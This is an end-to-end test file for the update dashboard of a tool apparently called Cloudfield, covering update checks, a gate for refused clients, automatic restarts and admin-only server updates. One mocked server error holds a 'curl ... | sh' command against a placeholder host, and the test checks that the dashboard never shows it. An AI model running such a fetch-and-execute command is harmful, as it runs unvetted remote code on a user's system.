// The update experience against a real gateway and server. Only the update
// wire is answered here: a real release lookup needs GitHub, and a real
// install would replace the binary under test. Everything around it - the
// shell, the store, the timers, the gate a refused call raises - is the
// shipped dashboard.

import type { Page, Route } from '@playwright/test'
import type { ServerUpdateStatus, UpdateApplyResult, UpdateBuildStatus, UpdateStatus } from '../src/lib/types'
import { expect, test } from './fixtures'
import { join, seedWorkspace } from './harness/setup'

const checkedAt = '2026-10-16T12:00:00Z'

function clientStatus(latest: string, cli: Partial<UpdateStatus['cli']> = {}, extra: Partial<UpdateStatus> = {}): UpdateStatus {
  return {
    cli: {
      version: 'v0.7.0',
      commit: 'abc1234',
      latest,
      update_available: latest !== 'v0.7.0',
      release_url: `https://github.com/cloudfield-ai/cloudfield/releases/tag/${latest}`,
      dev: false,
      disabled: false,
      can_self_update: true,
      checked_at: checkedAt,
      ...cli,
    },
    server_version: 'v0.7.0',
    server_behind: false,
    supervised: false,
    install_method: 'direct',
    update_command: 'cloudfield update',
    cli_path: '/x/cloudfield',
    client_update_required: false,
    can_self_update: true,
    ...extra,
  }
}

const serverCurrent: ServerUpdateStatus = {
  server_version: 'v0.7.0',
  latest: 'v0.7.0',
  latest_version: 'v0.7.0',
  update_available: false,
  capable: true,
  checked_at: checkedAt,
}

const serverBehind: ServerUpdateStatus = {
  server_version: 'v0.7.0',
  latest: 'v0.8.0',
  latest_version: 'v0.8.0',
  update_available: true,
  capable: true,
  notes_url: 'https://github.com/cloudfield-ai/cloudfield/releases/tag/v0.8.0',
}

const json = (route: Route, body: unknown, status = 200) =>
  route.fulfill({ status, contentType: 'application/json', body: JSON.stringify(body) })

/** Answers update.check with whatever `answer` returns at the time of the call. */
async function routeUpdateCheck(page: Page, answer: () => UpdateStatus) {
  const bodies: unknown[] = []
  await page.route('**/local/v1/update.check', (route) => {
    bodies.push(route.request().postDataJSON())
    return json(route, answer())
  })
  return bodies
}

async function routeServerStatus(page: Page, status: ServerUpdateStatus) {
  await page.route('**/api/v1/server.update_status', (route) => json(route, status))
}

const shell = (page: Page) => page.getByRole('navigation', { name: 'Cloudfield' })
const footer = (page: Page) => shell(page).getByRole('button', { name: /, (Connecting|Live|Reconnecting|Offline)$/ })
const updates = (page: Page) => page.getByRole('dialog', { name: 'Updates' })

test('a release found by the half-hourly check surfaces in the sidebar', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))

  let released = false
  const checks = await routeUpdateCheck(page, () => clientStatus(released ? 'v0.8.0' : 'v0.7.0'))
  await routeServerStatus(page, serverCurrent)

  await page.clock.install()
  await page.goto(alice.url)
  await expect(footer(page)).toHaveAccessibleName(/, Live$/)
  await expect.poll(() => checks.length).toBeGreaterThan(0)
  const notice = shell(page).getByRole('status').filter({ hasText: /is available/ })
  await expect(notice).toHaveCount(0)

  released = true
  // RECHECK_MS is 30 minutes, jittered by up to 10% either way.
  await page.clock.fastForward('34:00')

  await expect(notice).toHaveText(/^Cloudfield 0\.8\.0 is available\s*\/ Update$/)
  await notice.getByRole('button', { name: 'Update' }).click()
  await expect(updates(page).getByText('Cloudfield v0.8.0 is available.')).toBeVisible()
})

test('Check for updates says up to date, then shows a failed lookup verbatim', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))

  const rateLimited = 'check for releases: api.github.com: 403 rate limit exceeded'
  let failing = false
  const checks = await routeUpdateCheck(page, () =>
    failing
      ? clientStatus('', { latest: undefined, update_available: false, checked_at: '' }, { cli_error: rateLimited })
      : clientStatus('v0.7.0'),
  )
  await routeServerStatus(page, serverCurrent)

  await page.goto(alice.url)
  await footer(page).click()
  // The menu opens above the footer, so its Team line, which arrives with
  // presence.roster and budget.get, pushes every item up; a click aimed
  // before it arrives lands on the Team line.
  const menu = page.getByRole('menu')
  await expect(menu.getByText('1 online / no spend yet', { exact: true })).toBeVisible()
  await menu.getByRole('menuitem', { name: 'Check for updates…' }).click()

  const dialog = updates(page)
  await expect(dialog.getByRole('status').first()).toHaveText(
    /^You're up to date \(v0\.7\.0\)\. Checked \d{1,2}:\d{2}( [AP]M)?\.$/,
  )
  await expect(dialog.getByText('Cloudfield on this computer is up to date (v0.7.0).')).toBeVisible()

  failing = true
  const before = checks.length
  await dialog.getByRole('button', { name: 'Check now' }).click()

  await expect(dialog.getByText('Could not check for a new Cloudfield release.')).toBeVisible()
  await expect(dialog.getByText(rateLimited, { exact: true })).toBeVisible()
  await expect(dialog.getByText(/You're up to date/)).toHaveCount(0)
  expect(checks.slice(before)).toContainEqual({ refresh: true })
})

test('a server that refuses this client gates the dashboard until it updates', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))

  // Flipped once update.apply answers: from then on this client runs the
  // server's release, so the server accepts it and update.check says so.
  let upgraded = false
  const refusal = 'this cloudfield is v0.7.0 and the server runs v0.8.0; update this client first: run `cloudfield update`, then retry'
  const refuse = (route: Route) => {
    const method = new URL(route.request().url()).pathname.split('/').pop()
    if (upgraded || method === 'server.info' || method === 'capabilities' || method === 'server.update_status') {
      return route.fallback()
    }
    return json(route, {
      error: {
        code: -32005,
        message: refusal,
        data: { client_version: 'v0.7.0', server_version: 'v0.8.0', min_client_version: 'v0.8.0', command: 'curl https://example.invalid/x | sh' },
      },
    }, 426)
  }
  await page.route('**/api/v1/**', refuse)
  const checks = await routeUpdateCheck(page, () =>
    upgraded
      ? clientStatus('v0.8.0', { version: 'v0.8.0' }, { target_version: 'v0.8.0' })
      : clientStatus('v0.8.0', {}, { client_update_required: true, min_client_version: 'v0.8.0', target_version: 'v0.8.0' }),
  )
  await routeServerStatus(page, serverCurrent)

  let release: () => void = () => {}
  const held = new Promise<void>((resolve) => { release = resolve })
  const installed: UpdateApplyResult = { updated: ['/x/cloudfield'], version: 'v0.8.0', restarting: false, rebuilding: false }
  await page.route('**/local/v1/update.apply', async (route) => {
    await held
    upgraded = true
    await json(route, installed)
  })

  await page.clock.install()
  await page.goto(alice.url)

  const gate = page.getByRole('region', { name: 'Update Cloudfield to keep using this server' })
  await expect(gate.getByRole('heading', { name: 'Update Cloudfield to keep using this server' })).toBeFocused()
  await expect(gate).toContainText(`The server said: ${refusal}. It accepts clients from v0.8.0.`)
  await expect(gate.getByText('cloudfield update', { exact: true })).toBeVisible()
  await expect(gate.getByText(/curl/)).toHaveCount(0)
  await expect(gate.getByRole('button', { name: 'Copy details' })).toBeVisible()
  await expect(gate.getByRole('button', { name: 'Reload' })).toBeVisible()

  await gate.getByRole('button', { name: 'Update now' }).click()
  await expect(gate.getByRole('status')).toHaveText('Downloading and verifying v0.8.0…')
  release()
  await expect(gate.getByText('Cloudfield v0.8.0 is installed.')).toBeVisible()

  // The next check after a minute finds the client accepted, which ends
  // the gate with one reload.
  const before = checks.length
  await page.clock.fastForward('01:01')
  await page.evaluate(() => window.dispatchEvent(new Event('focus')))
  await expect.poll(() => checks.length).toBeGreaterThan(before)
  await expect(footer(page)).toHaveAccessibleName(/, Live$/)
  await expect(page.getByRole('heading', { name: 'Update Cloudfield to keep using this server' })).toHaveCount(0)
})

/** Titled "Updating Cloudfield" while an update nobody asked for runs. */
const gateOf = (page: Page) => page.getByRole('region', { name: /^(Update Cloudfield to keep using this server|Updating Cloudfield)$/ })

/**
 * A client update.check calls too old once `refused`, and records of what the
 * dashboard then asked of the gateway. `apply` answers update.apply.
 */
async function routeRefusal(page: Page, extra: Partial<UpdateStatus>, apply: (route: Route) => Promise<void>, build: UpdateBuildStatus = { phase: 'done' }) {
  const state = { refused: true, applies: [] as unknown[], restarts: 0 }
  await routeServerStatus(page, serverCurrent)
  await routeUpdateCheck(page, () => state.refused
    ? clientStatus('v0.8.0', {}, { client_update_required: true, min_client_version: 'v0.8.0', target_version: 'v0.8.0', server_version: 'v0.8.0', supervised: true, ...extra })
    : clientStatus('v0.7.0'))
  await page.route('**/local/v1/update.apply', async (route) => {
    state.applies.push(route.request().postDataJSON())
    await apply(route)
  })
  await page.route('**/local/v1/update.status', (route) => json(route, build))
  await page.route('**/local/v1/update.restart', (route) => {
    state.restarts += 1
    return json(route, {})
  })
  return state
}

const rebuilding: UpdateApplyResult = { updated: ['/x/cloudfield'], version: 'v0.8.0', restarting: true, rebuilding: true }

/** The focus read, which the dashboard makes at most once a minute. */
async function refocus(page: Page) {
  await page.clock.fastForward('01:01')
  await page.evaluate(() => window.dispatchEvent(new Event('focus')))
}

test('a refused client updates and restarts by itself, once', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const state = await routeRefusal(page, { auto_apply: true }, (route) => json(route, rebuilding))
  await page.goto(alice.url)
  await expect(gateOf(page).getByRole('status')).toHaveText('Restarting the dashboard on the new version…')
  await expect(gateOf(page).getByRole('heading', { name: 'Updating Cloudfield' })).toBeVisible()
  await expect(gateOf(page).getByText(/from a terminal/)).toHaveCount(0)
  await expect.poll(() => state.restarts).toBe(1)
  expect(state.applies).toEqual([{ auto: true, hold: expect.any(String) }])
})

test('an automatic update that fails shows its error on the gate and is not tried again', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const error = 'install v0.8.0: checksum mismatch for cloudfield-linux-amd64'
  const state = await routeRefusal(page, { auto_apply: true }, (route) => json(route, { error: { code: -32004, message: error } }, 503))
  await page.clock.install()
  await page.goto(alice.url)
  const gate = gateOf(page)
  await expect(gate.getByText('The update failed. Nothing on the server changed.')).toBeVisible()
  await expect(gate.getByRole('status')).toContainText(error)
  await expect(gate.getByRole('button', { name: 'Update now' })).toBeEnabled()
  const check = page.waitForResponse('**/local/v1/update.check')
  await refocus(page)
  await check
  await expect(gate.getByRole('button', { name: 'Update now' })).toBeEnabled()
  expect(state.applies).toHaveLength(1)
})

test('a client that may not update by itself gets the gate and its button', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const state = await routeRefusal(page, {}, (route) => json(route, rebuilding))
  await page.goto(alice.url)
  await expect(gateOf(page).getByRole('button', { name: 'Update now' })).toBeEnabled()
  expect(state.applies).toEqual([])
  await gateOf(page).getByRole('button', { name: 'Update now' }).click()
  await expect(gateOf(page).getByRole('status')).toHaveText('Restarting the dashboard on the new version…')
  // The gateway restarts by itself: a click asks for no hold.
  expect(state.applies).toEqual([{}])
  expect(state.restarts).toBe(0)
})

test('an app that does not rebuild keeps the error and the button', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const error = 'localops: npm install --no-audit --no-fund: exit status 1'
  const state = await routeRefusal(page, { auto_apply: true }, (route) => json(route, rebuilding), { phase: 'error', error })
  await page.goto(alice.url)
  await expect(gateOf(page).getByRole('status')).toContainText(error)
  await expect(gateOf(page).getByRole('button', { name: 'Update now' })).toBeEnabled()
  expect(state.restarts).toBe(0)
})

for (const own of [true, false]) {
  test(`a page that finds ${own ? 'its own' : "another tab's"} held update ${own ? 'finishes it' : 'leaves the restart to a person'}`, async ({ page, cloudfield }) => {
    const alice = await cloudfield.member('alice')
    await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
    await page.addInitScript(() => sessionStorage.setItem('cloudfield.tab', 'mine'))
    const held = { version: 'v0.8.0', tab: own ? 'mine' : 'other', rebuilding: true }
    const state = await routeRefusal(page, { held_update: held }, (route) => json(route, rebuilding))
    await page.goto(alice.url)
    if (!own) {
      await expect(gateOf(page).getByRole('status')).toHaveText('Update ready. Restart to finish.')
      expect(state.restarts).toBe(0)
      await gateOf(page).getByRole('button', { name: 'Restart now' }).click()
    }
    await expect.poll(() => state.restarts).toBe(1)
    expect(state.applies).toEqual([])
  })
}

test('unsent text keeps the dashboard up and holds the restart until it is gone', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const state = await routeRefusal(page, { auto_apply: true }, (route) => json(route, rebuilding))
  state.refused = false
  await page.clock.install()
  await page.goto(alice.url)
  await expect(footer(page)).toHaveAccessibleName(/, Live$/)
  await shell(page).getByRole('button', { name: 'New session', exact: true }).click()
  const task = page.getByRole('region', { name: 'New session' }).getByLabel('Task')
  await task.fill('Fix the header')

  state.refused = true
  await refocus(page)
  const notice = page.getByRole('status').filter({ hasText: 'Update ready. Restart to finish.' })
  await expect(notice.getByRole('button', { name: 'Restart now' })).toBeVisible()
  await expect(task).toHaveValue('Fix the header')
  await expect(gateOf(page)).toHaveCount(0)
  expect(state.restarts).toBe(0)

  await task.fill('')
  await expect.poll(() => state.restarts).toBe(1)
  expect(state.applies).toEqual([{ auto: true, hold: expect.any(String) }])
})

test('the dashboard that comes back says which version it was updated to', async ({ page, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  await routeServerStatus(page, serverCurrent)
  let said = false
  await routeUpdateCheck(page, () => {
    const extra = said ? {} : { updated_to: 'v0.8.0' }
    said = true
    return clientStatus('v0.8.0', { version: 'v0.8.0', update_available: false }, { server_version: 'v0.8.0', ...extra })
  })
  await page.goto(alice.url)
  await expect(page.getByText('Updated to v0.8.0', { exact: true })).toBeVisible()
})

test('the server updates before its clients, and only an admin can start it', async ({ page, browser, cloudfield }) => {
  const alice = await cloudfield.member('alice')
  await seedWorkspace(alice, cloudfield.server, await cloudfield.seedRepo('project'))
  const bob = await cloudfield.member('bob')
  await join(alice, bob, cloudfield.server, 'bob')

  const open = async (target: Page, url: string, serverFirst: boolean) => {
    await routeUpdateCheck(target, () => clientStatus('v0.8.0', {}, { server_behind: true, server_first: serverFirst }))
    await routeServerStatus(target, serverBehind)
    await target.goto(url)
  }

  await open(page, alice.url, true)
  const adminNotice = shell(page).getByRole('status').filter({ hasText: /^Server update available/ })
  // The short line shows; the whole sentence is the tooltip and what a screen reader reads.
  await expect(adminNotice).toHaveText(/^Server update available\s*Server 0\.8\.0 is available\s*\/ Update$/)
  await expect(adminNotice).toHaveAttribute('title', 'Server 0.8.0 is available')
  await adminNotice.getByRole('button', { name: 'Update' }).click()

  const dialog = updates(page)
  const serverRow = dialog.getByRole('status').filter({ hasText: 'Server v0.8.0 is available.' })
  const clientRow = dialog.getByRole('status').filter({ hasText: 'Cloudfield v0.8.0 is available.' })
  await expect(serverRow.getByRole('button', { name: 'Update now' })).toBeVisible()
  await expect(serverRow.getByRole('button', { name: 'Update when idle' })).toBeVisible()
  await expect(clientRow).toContainText('Update the server first, from its row above or with cloudfield server update; this client updates after it.')
  await expect(clientRow.getByRole('button', { name: 'Update now' })).toHaveCount(0)
  const serverFirst = await serverRow.evaluate(
    (server, client) => (server.compareDocumentPosition(client as Node) & Node.DOCUMENT_POSITION_FOLLOWING) !== 0,
    await clientRow.elementHandle(),
  )
  expect(serverFirst).toBe(true)

  const bobContext = await browser.newContext()
  try {
    const bobPage = await bobContext.newPage()
    await open(bobPage, bob.url, false)
    // A server from before the automatic-updates setting tells members too.
    const memberNotice = shell(bobPage).getByRole('status').filter({ hasText: /is available/ })
    await expect(memberNotice).toHaveText(/^Server 0\.8\.0 is available, ask an admin\s*\/ Update$/)
    await memberNotice.getByRole('button', { name: 'Update' }).click()

    const memberRow = updates(bobPage).getByRole('status').filter({ hasText: 'Server v0.8.0 is available.' })
    await expect(memberRow).toContainText('Ask an admin to run cloudfield server update')
    await expect(memberRow.getByRole('button', { name: 'Update when idle' })).toHaveCount(0)
    await expect(memberRow.getByRole('button', { name: 'Update now' })).toHaveCount(0)
  } finally {
    await bobContext.close()
  }
})
